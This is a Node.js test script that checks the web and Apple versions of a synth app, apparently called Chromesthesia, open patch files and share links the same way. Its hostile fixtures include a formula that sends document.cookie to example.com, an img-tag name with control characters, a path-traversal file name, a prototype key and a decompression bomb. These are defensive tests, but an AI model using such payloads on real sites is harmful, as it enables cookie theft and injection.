// Patch files and links between the web and the Apple app (roadmap 2.53), no browser, seconds.
//   format   the app's copy of the format is today's web's
//   cases    scripts/fixtures/native-files.json holds what this web makes of every shipped patch
//            as a link, of the first link ever sent, and of files and links that are damaged,
//            hostile or from another version. ChromaKit's tests (FilesTests.swift, on a Mac)
//            open the same ones and must come to the same patch or the same refusal, and must
//            make links with the same contents. Here: the fixture is what today's web says.
//   spelling what a person reads in the app is in U.S. English, as its App Store page is: no "colour"
//            beside "color". One lower-case word is a name in the code or the file, and stays.
//   node scripts/native-files-check.mjs           compare
//   node scripts/native-files-check.mjs --write   write the fixture again, after a change to the format
import fs from 'node:fs';
import path from 'node:path';
import { isDeepStrictEqual } from 'node:util';
import zlib from 'node:zlib';
import { load, root } from './patch-app.mjs';
import { FORMAT_FILE, PATCH_FILE, american, formatFile } from './native/resources.mjs';

const FIXTURE = path.join(root, 'scripts/fixtures/native-files.json');
const { PATCH } = load('patch/patchFormat.ts'), F = load('patch/patchFile.ts'), L = load('patch/patchLink.ts'), PAGE = 'https://chromesthesia.web.app/';
const fails = [], need = (ok, what) => { if (!ok) fails.push(what); };

// ---- the spelling
const british = (code) => [...code.matchAll(/"((?:[^"\\]|\\.)*)"/g)].map(m => m[1]).filter(t => /\s|^[A-Z]/.test(t) && t !== 'Colour Wheel' && american(t) !== t); // a patch's name stays: files find it by that
need(british('Text("The colour under it"), "Favourites", "colour", "color wheel"').length === 2, 'a planted "colour" is not found');
for (const dir of ['App', 'ChromaKit/Sources/ChromaKit', 'ChromaKit/Sources/ChromaKit/Resources']) for (const f of fs.readdirSync(path.join(root, 'native/apple', dir)).filter(f => /\.(swift|json)$/.test(f))) {
  for (const t of british(fs.readFileSync(path.join(root, 'native/apple', dir, f), 'utf8').replace(/^\s*\/\/.*$/gm, ''))) need(false, `${f} says "${t.slice(0, 80)}", not "${american(t).slice(0, 80)}"`);
}

need(fs.existsSync(FORMAT_FILE) && fs.readFileSync(FORMAT_FILE, 'utf8') === formatFile(), 'the app\'s format is not today\'s: run node scripts/native/resources.mjs patches');

// ---- links the web makes
const shipped = JSON.parse(fs.readFileSync(PATCH_FILE, 'utf8')), links = {};
const hash = (json) => `#patch=1.${zlib.deflateRawSync(json).toString('base64url')}z`;
for (const p of shipped) {
  const link = await L.patchLink(p.name, p.data, PAGE), back = await L.readLink(new URL(link).hash);
  need(!back.problem && back.name === p.name && back.skipped === 0, `${p.name}: the web can't open its own link: ${JSON.stringify(back.problem ?? back.skipped)}`);
  // The settings that may be null come back as null when the patch had none; ChromaKit's test expects the same.
  const none = Object.fromEntries(L.ORDER.filter(k => PATCH[k](null) === null).map(k => [k, null]));
  need(isDeepStrictEqual({ ...back.patch }, { ...none, ...p.data }), `${p.name} is another patch after its link on the web`);
  links[p.name] = link;
}
const first = JSON.parse(fs.readFileSync(path.join(root, 'scripts/fixtures/patch-link-1.json'), 'utf8')).hash;

// ---- what is refused, and what is only cut down
const file = (data, more) => JSON.stringify({ app: 'chromesthesia', version: 1, name: 'x', data, ...more });
const refused = {
  'not JSON': ['notAPatch', '{"app":'], 'null': ['notAPatch', 'null'], 'a list': ['notAPatch', '[1]'], 'another app': ['notAPatch', JSON.stringify({ app: 'x', version: 1, data: { bpm: 90 } })],
  'no settings': ['notAPatch', JSON.stringify({ app: 'chromesthesia', version: 1 })], 'another version': ['otherVersion', file({ bpm: 90 }, { version: 2 })], 'a version in words': ['otherVersion', file({ bpm: 90 }, { version: '1' })],
  'nothing usable': ['nothingToUse', file({ bpm: 'fast' })], 'only strangers': ['nothingToUse', file({ hello: 1 })],
};
const refusedLinks = {
  'cut short': ['damagedLink', hash('["x",90]').slice(0, -4)], 'no letters': ['damagedLink', '#patch=1.z'], 'not letters': ['damagedLink', '#patch=1.!!z'], 'not deflated': ['damagedLink', '#patch=1.aGVsbG8z'],
  'not a list': ['damagedLink', hash('{"a":1}')], 'empty': ['damagedLink', '#patch='], 'only a name': ['nothingToUse', hash('["x"]')], 'another version': ['otherVersion', hash('["x",90]').replace('=1.', '=2.')],
  'unfolds into 5 MB': ['damagedLink', hash(`["x","${'a'.repeat(5e6)}"]`)],
};
const word = { "That isn't": 'notAPatch', 'That patch was': 'otherVersion', 'That link was': 'otherVersion', 'That patch has': 'nothingToUse', 'That link is': 'damagedLink' };
const said = (o) => Object.entries(word).find(([w]) => o.problem?.startsWith(w))?.[1] ?? `opened: ${JSON.stringify(o)}`;
for (const [what, [why, text]] of Object.entries(refused)) need(said(F.readPatch(text)) === why, `${what}: the web says ${said(F.readPatch(text))}`);
for (const [what, [why, text]] of Object.entries(refusedLinks)) { const web = said(await L.readLink(text)); need(web === why, `${what}: the web says ${web}`); }

const adsr = (n, one = { attack: 0.5, decay: 0.2, sustain: 0.5, release: 1 }) => Array.from({ length: n }, () => one);
const droneVoices = (n) => Array.from({ length: n }, (_, i) => ({ type: ['triangle', 'bell'][i % 2], freq: 110 * (i + 1), volume: 0.4, detune: 3 * i, pan: 0, adsr: adsr(1)[0] }));
// As an older save has them: no rate and no cables.
const dials = Object.fromEntries(['timbre', 'tone', 'decay', 'hold', 'body', 'drift', 'space', 'size', 'shimmer', 'echo', 'echoTime', 'echoFeedback'].map(k => [k, 0.3]));
const steps = (f) => Array.from({ length: 16 }, (_, k) => f(k));
/** The sequencer's four voices; `more` is put over the last. */
const sequence = (more = {}) => Array.from({ length: 4 }, (_, i) => ({
  name: `Voice ${i}`, type: ['auto', 'sine', 'bell', 'square'][i], steps: steps(k => k % (i + 2) === 0), probability: steps(k => k / 15), duration: steps(k => 0.25 * (k + 1)), pitch: steps(k => 36 + 12 * i + k), volume: steps(() => 0.6), adsr: adsr(1)[0], ...(i === 3 && more),
}));
const given = {
  hostile: { bpm: 91, formulaX: 'fetch("https://example.com/" + document.cookie)', formulaY: 'w/', qMod: 1e9, baseFreq: 'loud', adsr: adsr(10000, {}), enabledVoices: [true], rack: { model: 'constructor' }, constructor: 1 },
  'out of range': { baseFreq: -5, glide: 1e300, scanCenterX: 7, triggerThreshold: -1, rootNoteIndex: 99, changeAmount: 0 },
  'wrong kinds': { bpm: true, patchName: 5, isScaleLocked: 1, isEvolving: 'true', voiceCount: '8', scaleName: 3, glide: null, playOnChange: null, scanSpeed: 2 },
  'lists of the wrong length': { adsr: adsr(15), enabledVoices: new Array(17).fill(false), voiceWaveShapes: new Array(16).fill('nonsense'), fewVoicesOn: new Array(8).fill(false), bpm: 77 },
  'any number of points': { voiceCount: 11, fewVoicesOn: [...new Array(9).fill(true), false], bpm: 82 }, 'no points': { voiceCount: 0, fewVoicesOn: new Array(16).fill(true), bpm: 83 }, 'switches from before': { voiceCount: 8, fewVoicesOn: [false, ...new Array(7).fill(true)], bpm: 84 },
  'one bad voice': { adsr: [...adsr(15), { attack: 1, decay: 1, sustain: 1 }], voiceWaveShapes: [...new Array(15).fill('sine'), 'Brass'], bpm: 78 },
  'a formula too long': { formulaX: `w/2${' '.repeat(2000)}`, formulaY: 'h/2', bpm: 79 },
  'effects': { characterEffect: 'drive', characterParams: { drive: 0.2, tone: 4, stranger: 0.5 }, movementEffect: 'nonsense', movementParams: { rate: 'fast' }, diffusionEffect: 'space', diffusionParams: [1], textureParams: { on: true }, patchName: 'Deep Sea Echo' },
  'made from no shipped patch': { patchName: null, bpm: 81 },
  'a drone': { isDroneEnabled: true, droneVoices: droneVoices(4), droneRack: dials, droneLfoTarget: 'pan', droneLfoAmount: 1, dronePreset: 'Crystal Caves' },
  'a drone, its parts wrong': { isDroneEnabled: 1, droneVoices: [...droneVoices(3), { ...droneVoices(1)[0], adsr: {} }], droneRack: { ...dials, tone: 'dark' }, droneLfoTarget: 'nonsense', droneFilterCutoff: 1e9, droneMovementEffect: 'phaser', droneMovementParams: { rate: 3 } },
  'a look': { visualColorMode: 'auto', visualPalette: ['#FF0080', '#00ff80'], visualPaletteName: 'Mine', visualBackgroundFilter: 'high-contrast', isVisualsEvolving: true, visualsEvolutionAmount: 7, isEvolutionLinked: false },
  'a look, its parts wrong': { visualColorMode: 'rainbow', visualPalette: ['#ff0080', 'red'], visualPaletteName: 'x'.repeat(81), visualBackgroundFilter: 'url(#spy)', isVisualsEvolving: 1, visualsEvolutionAmount: '1', isEvolutionLinked: null, bpm: 82 },
  'palettes of no size': { visualPalette: [], visualBackgroundFilter: 'none', visualColorMode: 'preset' },
  'a palette too long': { visualPalette: new Array(9).fill('#ffffff'), visualPaletteName: '' },
  'a sequence': { isDroneSequencerEnabled: true, droneSequencerBpm: 133, droneSequencerSwing: 0.3, droneSequencerVoices: sequence(), droneSequencerMasterVolumes: [0.1, 0.2, 0.3, 0.4], seqRack: { ...dials, rate: 0.7, cables: [{ from: 'steps', to: 'timbre', amount: 0.5 }] }, isSequencerGenerative: true, sequencerPreset: 'Night Drive', seqTextureEffect: 'none' },
  'a sequence, its numbers out of range': { droneSequencerBpm: 1e9, droneSequencerSwing: -1, droneSequencerVoices: sequence({ probability: steps(() => 7), duration: steps(() => 99), pitch: steps(() => 500), volume: steps(() => -1) }) },
  'a sequence, its parts wrong': { isDroneSequencerEnabled: 1, droneSequencerMasterVolumes: [1, 1, 1], seqRack: { ...dials, echo: true }, isSequencerGenerative: 'yes', sequencerPreset: 4, droneSequencerVoices: sequence().slice(1), droneSequencerBpm: 99 },
  ...Object.fromEntries(Object.entries({
    'steps as numbers': { steps: steps(() => 1) }, '15 steps': { steps: steps(() => true).slice(1) }, '17 pitches': { pitch: [...steps(() => 60), 60] }, 'a pitch in words': { pitch: steps(k => (k === 9 ? 'C4' : 60)) },
    'no name': { name: undefined }, 'a name too long': { name: 'x'.repeat(81) }, 'an unknown wave': { type: 'organ' }, 'no envelope': { adsr: undefined }, 'one volume for all': { volume: 0.5 }, 'no chances': { probability: undefined },
  }).map(([what, wrong]) => [`a sequence with ${what}`, { bpm: 82, droneSequencerVoices: sequence(wrong) }])),
  'a rack, part of it': { rack: { model: 'bell', bed: 'none', timbre: 0.5 }, bpm: 80 },
};
const cutDown = Object.fromEntries(Object.entries(given).map(([what, data]) => {
  const text = file(data), web = F.readPatch(text);
  need(!web.problem, `${what}: the web refuses it`);
  return [what, { text, patch: web.patch, leftOut: web.skipped }];
}));
const names = Object.fromEntries(['  Night   Drive ', '<img src=x>\u202Eevil\u0000', 'a'.repeat(90), '🎹'.repeat(70), '../a/b:c', '...', '', 'Blåbær\n\tdröm'].map(n => [n, [F.cleanName(n), F.patchFileName(n)]]));

const text = `${JSON.stringify({ links, first, refused, refusedLinks, cutDown, names }, null, 1)}\n`;
if (process.argv.includes('--write')) fs.writeFileSync(FIXTURE, text);
// By what the links hold: another zlib may pack the same patch into other letters.
const unpacked = (t) => t.replace(/#patch=1\.([\w-]+)z/g, (all, letters) => { try { return zlib.inflateRawSync(Buffer.from(letters, 'base64url')).toString(); } catch { return all; } });
need(fs.existsSync(FIXTURE) && unpacked(fs.readFileSync(FIXTURE, 'utf8')) === unpacked(text), 'the fixture is not what today\'s web says: run node scripts/native-files-check.mjs --write, and ChromaKit\'s tests on a Mac');
const letters = Object.values(links).map(l => l.length);
console.log(`links     ${letters.length}, ${Math.min(...letters)} to ${Math.max(...letters)} letters\nrefused   ${Object.keys(refused).length} files, ${Object.keys(refusedLinks).length} links\ncut down  ${Object.keys(cutDown).length} files`);
if (fails.length) { console.error(`\nFAIL\n- ${fails.join('\n- ')}`); process.exit(1); }
console.log('\nOK: the app is held to what the web says today');
